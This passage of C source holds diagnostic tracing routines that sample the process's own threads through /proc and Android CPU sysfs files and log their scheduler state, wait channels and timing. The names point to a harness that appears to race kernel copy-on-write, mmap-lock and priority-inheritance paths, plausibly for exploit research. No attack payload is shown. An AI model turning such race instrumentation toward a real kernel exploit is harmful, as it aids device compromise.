#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
  int observer_affinity_errno;
  int observer_core;
  int helper_core;
  unsigned long long observer_inherited_affinity;
  unsigned long long observer_allowed_affinity;
  unsigned long long observer_effective_affinity;
  unsigned long long pselect_state_samples;
  int pselect_first_state;
  int pselect_last_state;
  long long pselect_first_sample_us;
  long long pselect_last_sample_us;
  int pselect_first_observer_cpu;
  int pselect_last_observer_cpu;
#endif
#if defined(RMG_DIAG_READINESS_STATE_TRACE)
  struct readiness_monitor_state_event
      state_trace[READINESS_MONITOR_STATE_TRACE_CAP];
  atomic_int state_trace_count;
#endif
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
  int active_wchan_fd;
  int active_wchan_open_errno;
  unsigned int active_wchan_count;
  int active_wchan_truncated;
  struct readiness_active_wchan_event
      active_wchan_trace[READINESS_ACTIVE_WCHAN_TRACE_CAP];
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  struct readiness_schedstat_trace waiter_schedstat;
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
  struct readiness_schedstat_trace helper_schedstat;
#endif
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
  int block_seen;
  int block_state;
  int block_gate;
  int block_runnable_after_gate;
  int block_pselect_started;
  int block_pselect_active_at_state;
  int block_pselect_active_after_state;
  int block_pselect_active_after_wchan;
  int block_wchan_errno;
  int block_wchan_state_after;
  long long block_wchan_elapsed_us;
  unsigned long long block_polls;
  long long block_at_us;
  unsigned long long runnable_after_gate_polls;
  char block_wchan[128];
  atomic_int pselect_call_started;
#endif
};

static char readiness_task_state_cpu(int fd, int *last_cpu, int *priority) {
  if (last_cpu)
    *last_cpu = -1;
  if (priority)
    *priority = -1;
  char buf[512];
  ssize_t len = pread(fd, buf, sizeof(buf) - 1, 0);
  if (len <= 0)
    return 0;
  buf[len] = '\0';
  char *rparen = strrchr(buf, ')');
  if (!rparen || rparen[1] != ' ' || !rparen[2])
    return 0;
  if (!last_cpu && !priority)
    return rparen[2];
  /* /proc/<tid>/stat field 39 is the last CPU on which the task ran. */
  char *cursor = rparen + 2;
  char state = 0;
  for (int field = 3; field <= 39; field++) {
    while (*cursor == ' ')
      cursor++;
    if (!*cursor)
      break;
    char *token = cursor;
    while (*cursor && *cursor != ' ')
      cursor++;
    if (field == 3)
      state = *token;
    else if (field == 18 && priority) {
      *priority = (int)strtol(token, NULL, 10);
      /* A priority-only sample does not need fields after field 18. */
      if (!last_cpu)
        return state;
    } else if (field == 39 && last_cpu) {
      *last_cpu = (int)strtol(token, NULL, 10);
    }
  }
  return state;
}

#if RMG_DIAG_PI_OWNER_NICE1
void rmg_diag_pi_owner_scheduler_snapshot(const char *phase, int tid) {
  if (!phase)
    phase = "unknown";

  errno = 0;
  int policy = sched_getscheduler(tid);
  int policy_errno = policy < 0 ? errno : 0;

  struct sched_param param;
  memset(&param, 0, sizeof(param));
  errno = 0;
  int param_ret = sched_getparam(tid, &param);
  int param_errno = param_ret == 0 ? 0 : errno;

  errno = 0;
  int nice_value = getpriority(PRIO_PROCESS, tid);
  int nice_errno = errno;

  int proc_priority = -1;
  int last_cpu = -1;
  char proc_state = 0;
  char path[64];
  int path_len = snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  int stat_errno = 0;
  if (path_len < 0 || (size_t)path_len >= sizeof(path)) {
    stat_errno = ENAMETOOLONG;
  } else {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
      stat_errno = errno ? errno : EIO;
    } else {
      proc_state = readiness_task_state_cpu(fd, &last_cpu, &proc_priority);
      if (!proc_state)
        stat_errno = EPROTO;
      close(fd);
    }
  }

  char detail[256];
  snprintf(detail, sizeof(detail),
           "phase=%s,tid=%d,policy=%d,policy_errno=%d,rtprio=%d,"
           "param_errno=%d,nice=%d,nice_errno=%d,state=%c,"
           "proc_prio=%d,last_cpu=%d,stat_errno=%d",
           phase, tid, policy, policy_errno, param.sched_priority,
           param_errno, nice_value, nice_errno,
           proc_state ? proc_state : '?', proc_priority, last_cpu,
           stat_errno);
  pr_info("RMG_PI_OWNER_SCHED %s\n", detail);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-owner-sched", (unsigned long long)tid,
                           (unsigned long long)(unsigned int)proc_priority,
                           detail);
#endif
}
#endif

static char readiness_task_state(int fd) {
  return readiness_task_state_cpu(fd, NULL, NULL);
}

#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
static void readiness_trace_live_helper_syscall(
    struct readiness_block_monitor *monitor, unsigned long long polls,
    int waiter_stat_fd, const char *trigger) {
  char path[64];
  char syscall_data[256] = {0};
  snprintf(path, sizeof(path), "/proc/self/task/%d/syscall",
           monitor->helper_tid);
  long long at_us = readiness_now_us();
  char waiter_state_before = readiness_task_state(waiter_stat_fd);
  char helper_state_before =
      readiness_task_state(monitor->helper_stat_fd);
  int pselect_active_before = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  int syscall_errno = 0;
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    syscall_errno = errno;
  } else {
    ssize_t len = read(fd, syscall_data, sizeof(syscall_data) - 1);
    if (len < 0) {
      syscall_errno = errno;
    } else if (len == 0) {
      syscall_errno = EIO;
    } else {
      for (ssize_t i = 0; i < len; i++) {
        if (syscall_data[i] == '\n' || syscall_data[i] == '\r') {
          syscall_data[i] = '\0';
          break;
        }
      }
    }
    close(fd);
  }
  char helper_state_after =
      readiness_task_state(monitor->helper_stat_fd);
  char waiter_state_after = readiness_task_state(waiter_stat_fd);
  int pselect_active_after = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  long long elapsed_us = readiness_now_us() - at_us;
  pr_info("readiness live-D helper syscall trigger=%s "
          "waiter_tid=%d helper_tid=%d polls=%llu "
          "waiter_state_before=%c waiter_state_after=%c "
          "helper_state_before=%c helper_state_after=%c "
          "pselect_active_before=%d pselect_active_after=%d "
          "at_us=%lld elapsed_us=%lld errno=%d data=%s\n",
          trigger, monitor->tid, monitor->helper_tid, polls,
          waiter_state_before ? waiter_state_before : '?',
          waiter_state_after ? waiter_state_after : '?',
          helper_state_before ? helper_state_before : '?',
          helper_state_after ? helper_state_after : '?',
          pselect_active_before, pselect_active_after, at_us, elapsed_us,
          syscall_errno, syscall_data[0] ? syscall_data : "unavailable");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char detail[512];
  snprintf(detail, sizeof(detail),
           "trigger=%s,waiter_state_before=%c,waiter_state_after=%c,"
           "helper_state_before=%c,helper_state_after=%c,"
           "pselect_active_before=%d,pselect_active_after=%d,"
           "at_us=%lld,elapsed_us=%lld,errno=%d,data=%s",
           trigger, waiter_state_before ? waiter_state_before : '?',
           waiter_state_after ? waiter_state_after : '?',
           helper_state_before ? helper_state_before : '?',
           helper_state_after ? helper_state_after : '?',
           pselect_active_before, pselect_active_after, at_us, elapsed_us,
           syscall_errno, syscall_data[0] ? syscall_data : "unavailable");
  const char *stage = strcmp(trigger, "pselect-active") == 0
                          ? "readiness-live-pselect-helper-syscall"
                          : "readiness-live-D-helper-syscall";
  rmg_diag_checkpoint_text(stage, monitor->helper_tid, polls, detail);
#endif
}
#endif

#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
static void readiness_trace_live_helper_wchan(
    struct readiness_block_monitor *monitor, unsigned long long polls,
    int waiter_stat_fd, unsigned long long d_streak, char sampled_state,
    long long sample_at_us,
    int sample_gate_before, int sample_gate_after,
    int sample_pselect_before, int sample_pselect_after,
    const char *trigger) {
  char wchan[128] = {0};
  long long capture_start_us = readiness_now_us();
  long long at_us = 0;
  long long wchan_read_elapsed_us = 0;
  int wchan_errno = 0;
  int reset_errno = 0;
  int fd = monitor->helper_wchan_fd;
  if (fd < 0) {
    wchan_errno = monitor->helper_wchan_open_errno
                      ? monitor->helper_wchan_open_errno
                      : EBADF;
  } else {
    if (lseek(fd, 0, SEEK_SET) < 0) {
      reset_errno = errno;
      wchan_errno = reset_errno;
    } else {
      at_us = readiness_now_us();
      ssize_t len = read(fd, wchan, sizeof(wchan) - 1);
      wchan_read_elapsed_us = readiness_now_us() - at_us;
      if (len < 0) {
        wchan_errno = errno;
      } else if (len == 0) {
        wchan_errno = EIO;
      } else {
        for (ssize_t i = 0; i < len; i++) {
          if (wchan[i] == '\n' || wchan[i] == '\r') {
            wchan[i] = '\0';
            break;
          }
        }
      }
    }
  }
  char helper_state_after =
      readiness_task_state(monitor->helper_stat_fd);
  char waiter_state_after = readiness_task_state(waiter_stat_fd);
  int gate_after_read = atomic_load_explicit(
      &monitor->trigger_gate, memory_order_acquire);
  int pselect_after_read = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  long long elapsed_us = readiness_now_us() - capture_start_us;
  pr_info("readiness live helper wchan trigger=%s "
          "waiter_tid=%d helper_tid=%d polls=%llu d_streak=%llu "
          "sample_state=%c sample_gate=%d/%d "
          "sample_pselect_active=%d/%d "
          "sample_at_us=%lld "
          "helper_state_after=%c waiter_state_after=%c "
          "gate_after_read=%d pselect_active_after_read=%d "
          "wchan_read_at_us=%lld wchan_read_elapsed_us=%lld "
          "elapsed_us=%lld errno=%d reset_errno=%d wchan=%s\n",
          trigger, monitor->tid, monitor->helper_tid, polls, d_streak,
          sampled_state ? sampled_state : '?', sample_gate_before,
          sample_gate_after, sample_pselect_before, sample_pselect_after,
          sample_at_us,
          helper_state_after ? helper_state_after : '?',
          waiter_state_after ? waiter_state_after : '?', gate_after_read,
          pselect_after_read, at_us, wchan_read_elapsed_us, elapsed_us,
          wchan_errno, reset_errno, wchan[0] ? wchan : "unavailable");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char detail[512];
  snprintf(detail, sizeof(detail),
           "trigger=%s,sample_state=%c,sample_gate=%d/%d,"
           "sample_pselect_active=%d/%d,sample_at_us=%lld,"
           "helper_state_after=%c,waiter_state_after=%c,"
           "d_streak=%llu,gate_after_read=%d,"
            "pselect_active_after_read=%d,"
            "wchan_read_at_us=%lld,wchan_read_elapsed_us=%lld,"
            "elapsed_us=%lld,errno=%d,reset_errno=%d,wchan=%s",
           trigger, sampled_state ? sampled_state : '?', sample_gate_before,
           sample_gate_after, sample_pselect_before, sample_pselect_after,
           sample_at_us,
           helper_state_after ? helper_state_after : '?',
           waiter_state_after ? waiter_state_after : '?', d_streak,
            gate_after_read, pselect_after_read, at_us,
            wchan_read_elapsed_us, elapsed_us, wchan_errno, reset_errno,
            wchan[0] ? wchan : "unavailable");
  const char *stage = strcmp(trigger, "pselect-active") == 0
                          ? "readiness-live-pselect-helper-wchan"
                          : "readiness-live-D-helper-wchan";
#if defined(RMG_DIAG_LIVE_WCHAN_DURABLE_CHECKPOINT) && \
    RMG_DIAG_LIVE_WCHAN_DURABLE_CHECKPOINT
  rmg_diag_checkpoint_text_force(stage, monitor->helper_tid, polls, detail);
#else
  rmg_diag_checkpoint_text(stage, monitor->helper_tid, polls, detail);
#endif
#endif
}
#endif

#if defined(RMG_DIAG_LIVE_WCHAN_TRACE) && RMG_DIAG_LIVE_WCHAN_TRACE
static void readiness_trace_live_wchan(
    struct readiness_block_monitor *monitor, char task_state,
    unsigned long long polls, int gate, int runnable_after_gate,
    int pselect_active, int task_stat_fd) {
  char path[64];
  char wchan[128] = {0};
  snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", monitor->tid);
  long long start_us = readiness_now_us();
  int wchan_errno = 0;
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    wchan_errno = errno;
  } else {
    ssize_t len = read(fd, wchan, sizeof(wchan) - 1);
    if (len < 0) {
      wchan_errno = errno;
    } else if (len == 0) {
      wchan_errno = EIO;
    } else {
      for (ssize_t i = 0; i < len; i++) {
        if (wchan[i] == '\n' || wchan[i] == '\r') {
          wchan[i] = '\0';
          break;
        }
      }
    }
    close(fd);
  }
  int state_after = (int)(unsigned char)readiness_task_state(task_stat_fd);
  int pselect_active_after = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  long long elapsed_us = readiness_now_us() - start_us;
  pr_info("readiness live wchan tid=%d state_before=%c state_after=%c "
          "polls=%llu gate=%d runnable_after_gate=%d "
          "pselect_active_before=%d pselect_active_after=%d "
          "elapsed_us=%lld wchan_errno=%d wchan=%s\n",
          monitor->tid, task_state,
          state_after ? (char)state_after : '?', polls, gate,
          runnable_after_gate, pselect_active, pselect_active_after,
          elapsed_us, wchan_errno, wchan[0] ? wchan : "unavailable");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char detail[288];
  snprintf(detail, sizeof(detail),
           "state_before=%c,state_after=%c,gate=%d,"
           "runnable_after_gate=%d,pselect_active_before=%d,"
           "pselect_active_after=%d,elapsed_us=%lld,wchan_errno=%d,wchan=%s",
           task_state, state_after ? (char)state_after : '?', gate,
           runnable_after_gate, pselect_active, pselect_active_after,
           elapsed_us, wchan_errno, wchan[0] ? wchan : "unavailable");
  rmg_diag_checkpoint_text("readiness-live-wchan", monitor->tid, polls,
                           detail);
#endif
#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
  if (!monitor->live_d_helper_syscall_captured) {
    monitor->live_d_helper_syscall_captured = 1;
    readiness_trace_live_helper_syscall(monitor, polls, task_stat_fd,
                                        "waiter-D");
  }
#endif
}
#endif

static int readiness_open_task_stat(pid_t tid) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  return open(path, O_RDONLY | O_CLOEXEC);
}

#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
static int readiness_open_task_wchan(pid_t tid) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", tid);
  return open(path, O_RDONLY | O_CLOEXEC);
}
#endif

#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
static int readiness_open_task_schedstat(pid_t tid) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/self/task/%d/schedstat", tid);
  return open(path, O_RDONLY | O_CLOEXEC);
}

static void readiness_schedstat_record(
    struct readiness_schedstat_trace *trace, int fd, char task_state,
    unsigned long long polls, int pselect_active) {
  if (fd < 0)
    return;

  char buf[128];
  ssize_t len = pread(fd, buf, sizeof(buf) - 1, 0);
  if (len <= 0) {
    trace->read_errors++;
    trace->last_read_errno = len < 0 && errno ? errno : EIO;
    return;
  }
  buf[len] = '\0';

  struct readiness_schedstat_sample sample = {0};
  if (sscanf(buf, "%llu %llu %llu", &sample.runtime_ns,
             &sample.runqueue_wait_ns, &sample.timeslices) != 3) {
    trace->read_errors++;
    trace->last_read_errno = EINVAL;
    return;
  }

  sample.polls = polls;
  sample.at_us = readiness_now_us();
  sample.observer_cpu = sched_getcpu();
  sample.pselect_active = pselect_active;
  sample.task_state = task_state;
  trace->samples++;
  if (trace->stored < READINESS_SCHEDSTAT_TRACE_CAP) {
    trace->events[trace->stored++] = sample;
  } else {
    trace->events[READINESS_SCHEDSTAT_TRACE_CAP - 1] = sample;
    trace->truncated++;
  }
}

static void readiness_schedstat_flush(
    const struct readiness_schedstat_trace *trace, const char *target,
    int tid, int attempt) {
  pr_info("COWSCHED attempt=%d target=%s tid=%d samples=%llu stored=%u "
          "truncated=%u read_errors=%llu open_errno=%d last_read_errno=%d\n",
          attempt, target, tid, trace->samples, trace->stored,
          trace->truncated, trace->read_errors, trace->open_errno,
          trace->last_read_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char summary[192];
  snprintf(summary, sizeof(summary),
           "target=%s,samples=%llu,stored=%u,truncated=%u,read_errors=%llu,"
           "open_errno=%d,last_read_errno=%d",
           target, trace->samples, trace->stored, trace->truncated,
           trace->read_errors, trace->open_errno, trace->last_read_errno);
  rmg_diag_checkpoint_text("readiness-schedstat-summary", tid, attempt,
                           summary);
#endif
  for (unsigned int i = 0; i < trace->stored; i++) {
    const struct readiness_schedstat_sample *sample = &trace->events[i];
    pr_info("COWSCHED_SAMPLE attempt=%d target=%s tid=%d poll=%llu "
            "state=%c pselect_active=%d at_us=%lld observer_cpu=%d "
            "runtime_ns=%llu runqueue_wait_ns=%llu timeslices=%llu\n",
            attempt, target, tid, sample->polls,
            sample->task_state ? sample->task_state : '?',
            sample->pselect_active, sample->at_us, sample->observer_cpu,
            sample->runtime_ns, sample->runqueue_wait_ns,
            sample->timeslices);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char detail[224];
    snprintf(detail, sizeof(detail),
             "target=%s,state=%c,pselect_active=%d,at_us=%lld,"
             "observer_cpu=%d,runtime_ns=%llu,runqueue_wait_ns=%llu,"
             "timeslices=%llu",
             target, sample->task_state ? sample->task_state : '?',
             sample->pselect_active, sample->at_us, sample->observer_cpu,
             sample->runtime_ns, sample->runqueue_wait_ns,
             sample->timeslices);
    rmg_diag_checkpoint_text("readiness-schedstat-sample", tid,
                             sample->polls, detail);
#endif
  }
}
#endif

#if defined(RMG_DIAG_READINESS_STATE_TRACE)
static void readiness_monitor_state_mark(
    struct readiness_block_monitor *monitor, int target, int tid, char state,
    unsigned long long polls, int gate, int pselect_active, int observer_cpu,
    long long at_us) {
  int slot = atomic_fetch_add_explicit(&monitor->state_trace_count, 1,
                                       memory_order_relaxed);
  if (slot >= READINESS_MONITOR_STATE_TRACE_CAP)
    return;
  struct readiness_monitor_state_event *entry =
      &monitor->state_trace[slot];
  entry->at_us = at_us;
  entry->polls = polls;
  entry->tid = tid;
  entry->target = target;
  entry->state = (int)(unsigned char)state;
  entry->target_last_cpu = -1;
  entry->runnable_before = atomic_load_explicit(
      &monitor->runnable_after_gate, memory_order_acquire);
  entry->runnable_after = entry->runnable_before;
  entry->gate_before = gate;
  entry->gate_after = gate;
  entry->pselect_before = pselect_active;
  entry->pselect_after = pselect_active;
  entry->observer_cpu = observer_cpu;
}

#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
#define READINESS_CORE_CTL_PATH \
    "/sys/devices/system/cpu/cpu0/core_ctl/global_state"

static int readiness_core_ctl_masks(int fd,
                                    unsigned long long *online_mask_out,
                                    unsigned long long *isolated_mask_out) {
  if (fd < 0)
    return EBADF;
  if (lseek(fd, 0, SEEK_SET) < 0)
    return errno ? errno : EIO;

  char buf[4096];
  ssize_t len = read(fd, buf, sizeof(buf) - 1);
  if (len < 0)
    return errno ? errno : EIO;
  if ((size_t)len >= sizeof(buf) - 1)
    return EOVERFLOW;
  buf[len] = '\0';

  unsigned long long online_mask = 0;
  unsigned long long isolated_mask = 0;
  int current_cpu = -1;
  char *line = buf;
  while (line != NULL && *line != '\0') {
    char *next = strchr(line, '\n');
    if (next != NULL)
      *next++ = '\0';

    int value = 0;
    if (sscanf(line, " CPU: %d", &current_cpu) == 1) {
      /* The following Online / Isolated lines describe this CPU. */
    } else if (current_cpu >= 0 && current_cpu < 64 &&
               sscanf(line, " Online: %d", &value) == 1 && value != 0) {
      online_mask |= 1ULL << current_cpu;
    } else if (current_cpu >= 0 && current_cpu < 64 &&
               sscanf(line, " Isolated: %d", &value) == 1 && value != 0) {
      isolated_mask |= 1ULL << current_cpu;
    }
    line = next;
  }

  if (online_mask == 0)
    return EPROTO;
  *online_mask_out = online_mask;
  *isolated_mask_out = isolated_mask;
  return 0;
}

#if defined(RMG_DIAG_COW_ISOLATE_TRACE) && RMG_DIAG_COW_ISOLATE_TRACE
static void readiness_log_cpu_isolation(
    unsigned long long sample_poll,
    unsigned long long core_ctl_sample_poll, long long core_ctl_at_us) {
  static const int cpus[] = {4, 5, 6, 7};
  int isolate[sizeof(cpus) / sizeof(cpus[0])];
  int read_errno[sizeof(cpus) / sizeof(cpus[0])];
  int saved_errno = errno;
  for (size_t i = 0; i < sizeof(cpus) / sizeof(cpus[0]); i++) {
    isolate[i] = -1;
    read_errno[i] = 0;
    char path[96];
    int path_len = snprintf(path, sizeof(path),
                            "/sys/devices/system/cpu/cpu%d/isolate",
                            cpus[i]);
    if (path_len <= 0 || (size_t)path_len >= sizeof(path)) {
      read_errno[i] = ENAMETOOLONG;
      continue;
    }
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
      read_errno[i] = errno ? errno : EIO;
      continue;
    }
    char value[32];
    ssize_t len = read(fd, value, sizeof(value) - 1);
    int current_errno = len < 0 ? (errno ? errno : EIO) : 0;
    close(fd);
    if (len < 0) {
      read_errno[i] = current_errno;
      continue;
    }
    value[len] = '\0';
    if (sscanf(value, "%d", &isolate[i]) != 1)
      read_errno[i] = EPROTO;
  }
  long long isolate_at_us = readiness_now_us();
  pr_info("RMG_COW_ISOLATION sample_poll=%llu core_ctl_poll=%llu "
          "core_ctl_at_us=%lld isolate_at_us=%lld "
          "cpu4=%d/%d cpu5=%d/%d cpu6=%d/%d cpu7=%d/%d\n",
          sample_poll, core_ctl_sample_poll, core_ctl_at_us, isolate_at_us,
          isolate[0], read_errno[0], isolate[1], read_errno[1],
          isolate[2], read_errno[2], isolate[3], read_errno[3]);
  errno = saved_errno;
}
#endif

static void readiness_monitor_state_sample_mark(
    struct readiness_block_monitor *monitor, int target, int tid, char state,
    unsigned long long polls, int target_last_cpu, int runnable_before,
    int runnable_after, int gate_before, int gate_after, int pselect_before,
    int pselect_after, int observer_cpu, long long at_us,
    unsigned long long core_ctl_sample_poll, long long core_ctl_at_us,
    unsigned long long core_ctl_online_mask,
    unsigned long long core_ctl_isolated_mask, int core_ctl_errno) {
  int slot = atomic_fetch_add_explicit(&monitor->state_trace_count, 1,
                                       memory_order_relaxed);
  if (slot >= READINESS_MONITOR_STATE_TRACE_CAP)
    return;
  struct readiness_monitor_state_event *entry =
      &monitor->state_trace[slot];
  entry->at_us = at_us;
  entry->polls = polls;
  entry->tid = tid;
  entry->target = target;
  entry->state = (int)(unsigned char)state;
  entry->target_last_cpu = target_last_cpu;
  entry->runnable_before = runnable_before;
  entry->runnable_after = runnable_after;
  entry->gate_before = gate_before;
  entry->gate_after = gate_after;
  entry->pselect_before = pselect_before;
  entry->pselect_after = pselect_after;
  entry->observer_cpu = observer_cpu;
  entry->core_ctl_sample_poll = core_ctl_sample_poll;
  entry->core_ctl_at_us = core_ctl_at_us;
  entry->core_ctl_online_mask = core_ctl_online_mask;
  entry->core_ctl_isolated_mask = core_ctl_isolated_mask;
  entry->core_ctl_available_mask =
      core_ctl_online_mask & ~core_ctl_isolated_mask;
  entry->core_ctl_errno = core_ctl_errno;
}
#endif

#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
static void readiness_consumer_state_mark(
    struct readiness_block_monitor *monitor,
    const struct readiness_consumer_state_event *sample) {
  int slot = atomic_fetch_add_explicit(&monitor->consumer_trace_count, 1,
                                       memory_order_relaxed);
  if (slot >= READINESS_CONSUMER_STATE_TRACE_CAP)
    return;
  monitor->consumer_trace[slot] = *sample;
}
#endif

static void readiness_monitor_state_flush(
    const struct readiness_block_monitor *monitor, int route_attempt) {
  int count = atomic_load_explicit(&monitor->state_trace_count,
                                   memory_order_acquire);
  int truncated = count > READINESS_MONITOR_STATE_TRACE_CAP;
  if (truncated)
    count = READINESS_MONITOR_STATE_TRACE_CAP;
  pr_info("COWSTATE attempt=%d events=%d capacity=%d truncated=%d\n",
          route_attempt, count, READINESS_MONITOR_STATE_TRACE_CAP, truncated);
  for (int i = 0; i < count; i++) {
    const struct readiness_monitor_state_event *entry =
        &monitor->state_trace[i];
    const char *target = entry->target == 0 ? "waiter" :
                         entry->target == 1 ? "mprotect-helper" :
                                               "mmap-locker";
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET
    if (entry->target == 0)
      target = "pi-owner";
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    pr_info("COWSTATE attempt=%d target=%s tid=%d state=%d polls=%llu "
            "target_last_cpu=%d runnable=%d/%d gate=%d/%d "
            "pselect_active=%d/%d observer_cpu=%d at_us=%lld "
            "core_ctl_sample_poll=%llu core_ctl_at_us=%lld "
            "online_mask=%016llx isolated_mask=%016llx "
            "available_mask=%016llx core_ctl_errno=%d\n",
            route_attempt, target, entry->tid, entry->state, entry->polls,
            entry->target_last_cpu, entry->runnable_before,
            entry->runnable_after, entry->gate_before, entry->gate_after,
            entry->pselect_before, entry->pselect_after,
            entry->observer_cpu, entry->at_us,
            entry->core_ctl_sample_poll, entry->core_ctl_at_us,
            entry->core_ctl_online_mask, entry->core_ctl_isolated_mask,
            entry->core_ctl_available_mask, entry->core_ctl_errno);
#else
    pr_info("COWSTATE attempt=%d target=%s tid=%d state=%d polls=%llu "
            "target_last_cpu=%d runnable=%d/%d gate=%d/%d "
            "pselect_active=%d/%d observer_cpu=%d at_us=%lld\n",
            route_attempt, target, entry->tid, entry->state, entry->polls,
            entry->target_last_cpu, entry->runnable_before,
            entry->runnable_after, entry->gate_before, entry->gate_after,
            entry->pselect_before, entry->pselect_after,
            entry->observer_cpu, entry->at_us);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char detail[384];
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    snprintf(detail, sizeof(detail),
             "target=%s,state=%d,polls=%llu,target_last_cpu=%d,"
             "runnable=%d/%d,gate=%d/%d,pselect_active=%d/%d,"
             "observer_cpu=%d,core_ctl_sample_poll=%llu,core_ctl_at_us=%lld,"
             "online_mask=%016llx,isolated_mask=%016llx,"
             "available_mask=%016llx,core_ctl_errno=%d",
             target, entry->state, entry->polls, entry->target_last_cpu,
             entry->runnable_before, entry->runnable_after,
             entry->gate_before, entry->gate_after,
             entry->pselect_before, entry->pselect_after,
             entry->observer_cpu, entry->core_ctl_sample_poll,
             entry->core_ctl_at_us, entry->core_ctl_online_mask,
             entry->core_ctl_isolated_mask, entry->core_ctl_available_mask,
             entry->core_ctl_errno);
#else
    snprintf(detail, sizeof(detail),
             "target=%s,state=%d,polls=%llu,target_last_cpu=%d,"
             "runnable=%d/%d,gate=%d/%d,pselect_active=%d/%d,observer_cpu=%d",
             target, entry->state, entry->polls, entry->target_last_cpu,
             entry->runnable_before, entry->runnable_after,
             entry->gate_before, entry->gate_after,
             entry->pselect_before, entry->pselect_after,
             entry->observer_cpu);
#endif
    rmg_diag_checkpoint_text("readiness-monitor-state", entry->tid,
                             (unsigned long long)entry->at_us, detail);
#endif
  }
}

#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
static void readiness_active_wchan_capture(
    struct readiness_block_monitor *monitor, int task_stat_fd,
    char state_before, unsigned long long polls,
    int gate_before, int runnable_before, int pselect_before) {
  if (monitor->active_wchan_count >= READINESS_ACTIVE_WCHAN_TRACE_CAP) {
    monitor->active_wchan_truncated = 1;
    return;
  }

  struct readiness_active_wchan_event *entry =
      &monitor->active_wchan_trace[monitor->active_wchan_count++];
  memset(entry, 0, sizeof(*entry));
  entry->start_us = readiness_now_us();
  entry->polls = polls;
  entry->tid = monitor->tid;
  entry->state_before = (int)(unsigned char)state_before;
  entry->gate_before = gate_before;
  entry->runnable_before = runnable_before;
  entry->pselect_before = pselect_before;
  int saved_errno = errno;
  errno = 0;
  if (monitor->active_wchan_fd < 0) {
    entry->wchan_errno = monitor->active_wchan_open_errno
        ? monitor->active_wchan_open_errno : EBADF;
  } else if (lseek(monitor->active_wchan_fd, 0, SEEK_SET) < 0) {
    entry->wchan_errno = errno ? errno : EIO;
  } else {
    ssize_t len = read(monitor->active_wchan_fd, entry->wchan,
                       sizeof(entry->wchan) - 1);
    if (len < 0) {
      entry->wchan_errno = errno ? errno : EIO;
    } else if (len == 0) {
      entry->wchan_errno = EIO;
    } else {
      entry->wchan[len] = '\0';
      for (ssize_t i = 0; i < len; i++) {
        if (entry->wchan[i] == '\n' || entry->wchan[i] == '\r') {
          entry->wchan[i] = '\0';
          break;
        }
      }
    }
  }
  entry->state_after =
      (int)(unsigned char)readiness_task_state(task_stat_fd);
  entry->gate_after = atomic_load_explicit(&monitor->trigger_gate,
                                           memory_order_acquire);
  entry->runnable_after = atomic_load_explicit(
      &monitor->runnable_after_gate, memory_order_acquire);
  entry->pselect_after = atomic_load_explicit(&monitor->pselect_active,
                                             memory_order_acquire);
  entry->end_us = readiness_now_us();
  entry->observer_cpu = sched_getcpu();
  errno = saved_errno;
}

static void readiness_active_wchan_flush(
    const struct readiness_block_monitor *monitor, int route_attempt) {
  pr_info("COWWCHAN attempt=%d tid=%d open_errno=%d events=%u "
          "capacity=%d truncated=%d\n",
          route_attempt, monitor->tid, monitor->active_wchan_open_errno,
          monitor->active_wchan_count, READINESS_ACTIVE_WCHAN_TRACE_CAP,
          monitor->active_wchan_truncated);
